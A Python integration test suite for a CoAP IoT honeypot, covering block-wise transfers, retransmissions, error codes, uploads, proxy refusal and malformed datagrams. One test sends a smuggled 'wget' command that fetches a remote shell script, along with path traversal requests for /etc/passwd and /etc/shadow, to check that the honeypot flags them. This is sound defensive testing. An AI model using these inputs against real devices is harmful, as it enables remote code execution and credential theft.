"""The CoAP honeypot against the aiocoap client and hand-made datagrams."""

import asyncio
import hashlib
import socket
from collections.abc import Iterator
from typing import Any

import aiocoap
import pytest

from honeypot.deception.iot.coap.codec import (
    ACCEPT,
    BAD_OPTION,
    BAD_REQUEST,
    BLOCK1,
    BLOCK2,
    CHANGED,
    CONTENT,
    CONTENT_FORMAT,
    CONTINUE,
    DELETE,
    GET,
    IF_MATCH,
    IF_NONE_MATCH,
    METHOD_NOT_ALLOWED,
    NOT_ACCEPTABLE,
    NOT_FOUND,
    OBSERVE,
    POST,
    PRECONDITION_FAILED,
    PROXY_SCHEME,
    PROXY_URI,
    PROXYING_NOT_SUPPORTED,
    PUT,
    REQUEST_ENTITY_INCOMPLETE,
    REQUEST_ENTITY_TOO_LARGE,
    URI_HOST,
    URI_PATH,
    URI_QUERY,
    Block,
    Message,
    Type,
    decode,
    uint,
)
from honeypot.network.udp import UDPListener
from honeypot.telemetry.events import EventType, Transport
from tests.integration.conftest import PluginStarter, RunningPlugin

Options = list[tuple[int, bytes]]
FAST = {"connection_rate_per_source": 1000, "connection_burst_per_source": 1000}
NMAP_PROBE = b"@\x01\x01\xce\xbb.well-known\x04core"


class Client:
    """One UDP socket, which the honeypot sees as one session."""

    def __init__(self, port: int) -> None:
        self.socket = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self.socket.connect(("127.0.0.1", port))
        self.message_id = 100

    def close(self) -> None:
        self.socket.close()

    def _exchange(self, data: bytes, wait: float) -> bytes | None:
        self.socket.settimeout(wait)
        self.socket.send(data)
        try:
            return self.socket.recv(65535)
        except TimeoutError:
            return None

    async def raw(self, data: bytes, wait: float = 2.0) -> bytes | None:
        return await asyncio.to_thread(self._exchange, data, wait)

    async def request(
        self,
        code: int,
        path: str,
        payload: bytes = b"",
        options: Options | None = None,
        kind: Type = Type.CON,
    ) -> Message:
        self.message_id += 1
        segments = [(URI_PATH, part.encode()) for part in path.split("/") if part]
        message = Message(
            kind, code, self.message_id, b"tk", [*segments, *(options or [])], payload
        )
        raw = await self.raw(message.encode())
        assert raw is not None
        reply = decode(raw)
        assert reply.token == b"tk"
        if kind is Type.CON:
            assert (reply.type, reply.message_id) == (Type.ACK, self.message_id)
        else:
            assert reply.type is Type.NON
        return reply


@pytest.fixture
def connect() -> Iterator[Any]:
    clients: list[Client] = []

    def make(running: RunningPlugin) -> Client:
        client = Client(running.port(UDPListener))
        clients.append(client)
        return client

    yield make
    for client in clients:
        client.close()


def rule_ids(running: RunningPlugin, event_type: EventType) -> list[str]:
    return [event.data["rule_id"] for event in running.events(event_type)]


async def test_aiocoap_lists_reads_and_changes_resources(start_plugin: PluginStarter) -> None:
    coap = await start_plugin("coap", limits=FAST)
    base = f"coap://127.0.0.1:{coap.port(UDPListener)}"
    context = await aiocoap.Context.create_client_context()

    async def request(code: Any, path: str, payload: bytes = b"") -> Any:
        message = aiocoap.Message(code=code, uri=base + path, payload=payload)
        return await asyncio.wait_for(context.request(message).response, 10)

    firmware = bytes(range(256)) * 20
    try:
        # The list is larger than one reply may be, so this also reassembles blocks.
        listing = await request(aiocoap.GET, "/.well-known/core")
        before = await request(aiocoap.GET, "/actuators/lock")
        changed = await request(aiocoap.PUT, "/actuators/lock", b"unlocked")
        after = await request(aiocoap.GET, "/actuators/lock")
        uploaded = await request(aiocoap.PUT, "/firmware", firmware)
    finally:
        await context.shutdown()
    assert b'</actuators/lock>;rt="lock";if="actuator";ct=0' in listing.payload
    assert len(listing.payload) > 300
    assert before.payload == b"locked"
    assert str(changed.code) == "2.04 Changed"
    assert after.payload == b"unlocked"
    assert str(uploaded.code) == "2.04 Changed"

    await coap.flush()
    requests = coap.events(EventType.REQUEST_RECEIVED)
    assert [(event.data["method"], event.data["target"]) for event in requests] == [
        ("GET", "/.well-known/core"),
        ("GET", "/actuators/lock"),
        ("PUT", "/actuators/lock"),
        ("GET", "/actuators/lock"),
        ("PUT", "/firmware"),
    ]
    assert requests[0].transport == Transport.UDP
    assert requests[2].data["body_preview"] == "unlocked"
    (upload,) = coap.events(EventType.FILE_UPLOADED)
    assert upload.data["filename"] == "/firmware"
    assert upload.data["size"] == len(firmware)
    assert upload.data["sha256"] == hashlib.sha256(firmware).hexdigest()
    assert rule_ids(coap, EventType.EXPLOIT_ATTEMPT) == [
        "coap-device-control",
        "coap-firmware-update",
    ]
    assert rule_ids(coap, EventType.SERVICE_ENUMERATED) == ["coap-resource-discovery"]
    finding = coap.events(EventType.EXPLOIT_ATTEMPT)[0]
    assert finding.data["related_event_id"] == str(requests[2].event_id)


async def test_a_scanner_probe_gets_a_small_first_block(
    start_plugin: PluginStarter, connect: Any
) -> None:
    coap = await start_plugin("coap")
    raw = await connect(coap).raw(NMAP_PROBE)
    assert raw is not None
    assert raw.startswith(b"\x60\x45\x01\xce")
    assert len(raw) <= 3 * len(NMAP_PROBE)
    reply = decode(raw)
    assert reply.uint(CONTENT_FORMAT) == 40
    assert reply.payload == b'</device/info>;rt="device.info";'
    block = reply.first(BLOCK2)
    assert block is not None
    assert Block.decode(block) == Block(0, True, 1)


async def test_blocks_can_be_read_one_by_one(start_plugin: PluginStarter, connect: Any) -> None:
    text = "".join(f"{number:04d}" for number in range(100))
    resources = [{"path": "log", "payload": text}]
    coap = await start_plugin("coap", {"resources": resources}, limits=FAST)
    client = connect(coap)
    body = b""
    for number in range(25):
        options = [(BLOCK2, Block(number, False, 0).encode())]
        reply = await client.request(GET, "log", options=options)
        assert reply.code == CONTENT
        assert Block.decode(reply.first(BLOCK2) or b"") == Block(number, number < 24, 0)
        body += reply.payload
    assert body.decode() == text
    past = await client.request(GET, "log", options=[(BLOCK2, Block(25, False, 0).encode())])
    assert past.code == BAD_REQUEST
    await coap.flush()
    assert len(coap.events(EventType.REQUEST_RECEIVED)) == 1


async def test_replies_never_exceed_the_byte_budget(
    start_plugin: PluginStarter, connect: Any
) -> None:
    coap = await start_plugin("coap", {"resources": [{"path": "a", "payload": "x" * 5000}]})
    client = connect(coap)
    probe = Message(Type.CON, GET, 1, options=[(URI_PATH, b"a")]).encode()
    assert len(probe) == 6
    # 18 bytes do not hold even a 16-byte block; the retransmission raises the budget.
    assert await client.raw(probe, wait=0.3) is None
    raw = await client.raw(probe)
    assert raw is not None
    assert len(raw) <= 36
    assert decode(raw).payload == b"x" * 16
    await coap.flush()
    (request,) = coap.events(EventType.REQUEST_RECEIVED)
    assert "coap:suppressed" in request.tags


async def test_retransmissions_are_answered_but_recorded_once(
    start_plugin: PluginStarter, connect: Any
) -> None:
    coap = await start_plugin("coap")
    client = connect(coap)
    message = Message(Type.CON, PUT, 9, b"t", [(URI_PATH, b"firmware")], b"2.0").encode()
    first = await client.raw(message)
    assert first is not None
    assert decode(first).code == CHANGED
    assert await client.raw(message) == first
    # The same message id with other content is a new request.
    other = Message(Type.CON, GET, 9, b"t", [(URI_PATH, b"firmware")]).encode()
    raw = await client.raw(other)
    assert raw is not None
    assert decode(raw).payload == b"2.0"
    await coap.flush()
    assert len(coap.events(EventType.REQUEST_RECEIVED)) == 2


async def test_changes_are_seen_by_later_sessions_of_the_same_source(
    start_plugin: PluginStarter, connect: Any
) -> None:
    coap = await start_plugin("coap")
    reply = await connect(coap).request(
        PUT, "device/config", b'{"ssid":"x"}', [(CONTENT_FORMAT, uint(50))]
    )
    assert reply.code == CHANGED
    reply = await connect(coap).request(GET, "device/config")
    assert reply.payload == b'{"ssid":"x"}'
    assert reply.uint(CONTENT_FORMAT) == 50


async def test_errors(start_plugin: PluginStarter, connect: Any) -> None:
    coap = await start_plugin("coap", limits=FAST)
    client = connect(coap)
    cases: list[tuple[int, str, Options, int]] = [
        (GET, "missing", [], NOT_FOUND),
        (GET, "", [], NOT_FOUND),
        (PUT, "missing", [], NOT_FOUND),
        (PUT, "missing", [(IF_MATCH, b"")], PRECONDITION_FAILED),
        (PUT, "missing", [(IF_MATCH, b""), (BLOCK1, b"\x0a")], PRECONDITION_FAILED),
        (PUT, "sensors/humidity", [], METHOD_NOT_ALLOWED),
        (DELETE, "actuators/light", [], METHOD_NOT_ALLOWED),
        (POST, ".well-known/core", [], METHOD_NOT_ALLOWED),
        (31, "actuators/light", [], METHOD_NOT_ALLOWED),
        (PUT, "actuators/light", [(IF_NONE_MATCH, b"")], PRECONDITION_FAILED),
        (PUT, "actuators/light", [(IF_MATCH, b"\x01")], PRECONDITION_FAILED),
        (PUT, "actuators/light", [(IF_MATCH, b"")], CHANGED),
        (GET, "sensors/humidity", [(ACCEPT, uint(50))], NOT_ACCEPTABLE),
        (GET, "sensors/humidity", [(9, b"")], BAD_OPTION),
        (GET, "sensors/humidity", [(BLOCK2, b"\x07")], BAD_REQUEST),
        (GET, "sensors/humidity", [(OBSERVE, b""), (65000, b"x")], CONTENT),
    ]
    for code, path, options, expected in cases:
        reply = await client.request(code, path, options=options)
        assert reply.code == expected, (code, path, options)
        assert reply.first(OBSERVE) is None
    await coap.flush()
    requests = coap.events(EventType.REQUEST_RECEIVED)
    assert len(requests) == len(cases)
    assert requests[8].data["method"] == "0.31"
    headers = [tuple(pair) for pair in requests[-1].data["headers"]]
    assert headers == [("Observe", "0"), ("Option-65000", "78")]
    (violation,) = coap.events(EventType.PROTOCOL_VIOLATION)
    assert violation.data["detail"] == "reserved block size"


async def test_uploads_in_blocks(start_plugin: PluginStarter, connect: Any) -> None:
    coap = await start_plugin("coap", {"max_upload_bytes": 1024}, limits=FAST)
    client = connect(coap)

    async def put(number: int, more: bool, payload: bytes, path: str = "actuators/light") -> int:
        options = [(BLOCK1, Block(number, more, 2).encode())]
        reply: Message = await client.request(PUT, path, payload, options)
        return reply.code

    assert await put(0, True, b"a" * 64) == CONTINUE
    assert await put(1, False, b"b" * 10) == CHANGED
    reply = await client.request(GET, "actuators/light")
    assert reply.payload == b"a" * 64 + b"b" * 10
    # A block out of order, a short block and one for another path end the upload.
    assert await put(1, True, b"c" * 64) == REQUEST_ENTITY_INCOMPLETE
    assert await put(0, True, b"c" * 63) == REQUEST_ENTITY_INCOMPLETE
    assert await put(0, True, b"c" * 64) == CONTINUE
    assert await put(1, False, b"c", "actuators/lock") == REQUEST_ENTITY_INCOMPLETE
    assert await put(0, True, b"c" * 64, "missing") == NOT_FOUND
    assert await put(0, True, b"c" * 64, "sensors/humidity") == METHOD_NOT_ALLOWED
    for number in range(16):
        assert await put(number, True, b"d" * 64) == CONTINUE
    assert await put(16, True, b"d" * 64) == REQUEST_ENTITY_TOO_LARGE
    await coap.flush()
    (upload,) = coap.events(EventType.FILE_UPLOADED)
    assert upload.data["size"] == 74


async def test_large_bodies_are_recorded_but_not_kept(
    start_plugin: PluginStarter, connect: Any
) -> None:
    coap = await start_plugin("coap")
    client = connect(coap)
    body = b"\x7fELF" + b"\xff" * 2000
    assert (await client.request(POST, "firmware", body)).code == CHANGED
    assert (await client.request(GET, "firmware")).payload == b"1.4.7"
    await coap.flush()
    (upload,) = coap.events(EventType.FILE_UPLOADED)
    assert upload.data["sha256"] == hashlib.sha256(body).hexdigest()
    request = coap.events(EventType.REQUEST_RECEIVED)[0]
    assert request.data["body_size"] == len(body)
    assert request.data["body_preview"].startswith("<2004 bytes: 7f454c46")


async def test_proxy_requests_are_refused(start_plugin: PluginStarter, connect: Any) -> None:
    coap = await start_plugin("coap")
    client = connect(coap)
    target = b"http://203.0.113.9/"
    reply = await client.request(GET, "", options=[(PROXY_URI, target)])
    assert reply.code == PROXYING_NOT_SUPPORTED
    options = [(URI_HOST, b"203.0.113.9"), (PROXY_SCHEME, b"http")]
    reply = await client.request(GET, "x", options=options)
    assert reply.code == PROXYING_NOT_SUPPORTED
    await coap.flush()
    probes = coap.events(EventType.SERVICE_ENUMERATED)
    assert [event.data["rule_id"] for event in probes] == ["coap-proxy-request"] * 2
    assert [event.data["resource"] for event in probes] == [target.decode(), "http"]
    assert coap.events(EventType.REQUEST_RECEIVED)[1].data["host"] == "203.0.113.9"


async def test_download_commands_and_traversal(start_plugin: PluginStarter, connect: Any) -> None:
    coap = await start_plugin("coap")
    client = connect(coap)
    query = [(URI_QUERY, b"cmd=wget http://203.0.113.9/m.sh"), (URI_QUERY, b"n=1")]
    await client.request(POST, "run", options=query)
    await client.request(GET, "../../etc/passwd")
    await client.request(GET, "../../etc/shadow")
    await coap.flush()
    assert rule_ids(coap, EventType.EXPLOIT_ATTEMPT) == [
        "coap-download-command",
        "coap-path-traversal",
    ]
    request = coap.events(EventType.REQUEST_RECEIVED)[0]
    assert request.data["query"] == "cmd=wget http://203.0.113.9/m.sh&n=1"
    assert request.data["target"] == "/run?cmd=wget http://203.0.113.9/m.sh&n=1"


async def test_non_confirmable_requests_and_filters(
    start_plugin: PluginStarter, connect: Any
) -> None:
    coap = await start_plugin("coap")
    options = [(URI_QUERY, b"rt=humidity"), (BLOCK2, Block(0, False, 6).encode())]
    client = connect(coap)
    reply = await client.request(GET, ".well-known/core", options=options, kind=Type.NON)
    assert reply.payload == b'</sensors/humidity>;rt="humidity";if="sensor";ct=0'


async def test_pings_and_bad_datagrams(start_plugin: PluginStarter, connect: Any) -> None:
    coap = await start_plugin("coap")
    client = connect(coap)
    assert await client.raw(b"\x40\x00\x12\x34") == b"\x70\x00\x12\x34"
    assert await client.raw(b"\x40\x00\x12\x35") == b"\x70\x00\x12\x35"
    # A broken confirmable message is reset; anything else gets no answer.
    assert await client.raw(b"\x40\x01\x00\x01\xff") == b"\x70\x00\x00\x01"
    for data in (
        b"\x50\x01\x00\x02\xff",
        b"\x16\x03\x01\x00",
        b"\x00",
        b"\x60\x45\x00\x03\xffreflected",
        b"\x40\x45\x00\x04",
        b"\x60\x01\x00\x05",
        b"\x70\x00\x00\x06",
    ):
        assert await client.raw(data, wait=0.1) is None, data
    await coap.flush()
    assert rule_ids(coap, EventType.SERVICE_ENUMERATED) == ["coap-ping"]
    reasons = [event.data["reason"] for event in coap.events(EventType.PROTOCOL_VIOLATION)]
    assert reasons == ["coap_malformed"] * 4 + ["coap_unexpected_message"] * 3


async def test_a_large_block_is_cut_at_the_same_position(
    start_plugin: PluginStarter, connect: Any
) -> None:
    text = "".join(f"{number:04d}" for number in range(100))
    coap = await start_plugin("coap", {"resources": [{"path": "log", "payload": text}]})
    options = [(BLOCK2, Block(1, False, 3).encode())]
    reply = await connect(coap).request(GET, "log", options=options)
    # The budget holds 16 bytes of the 128-byte block that was asked for.
    assert Block.decode(reply.first(BLOCK2) or b"") == Block(8, True, 0)
    assert reply.payload.decode() == text[128:144]
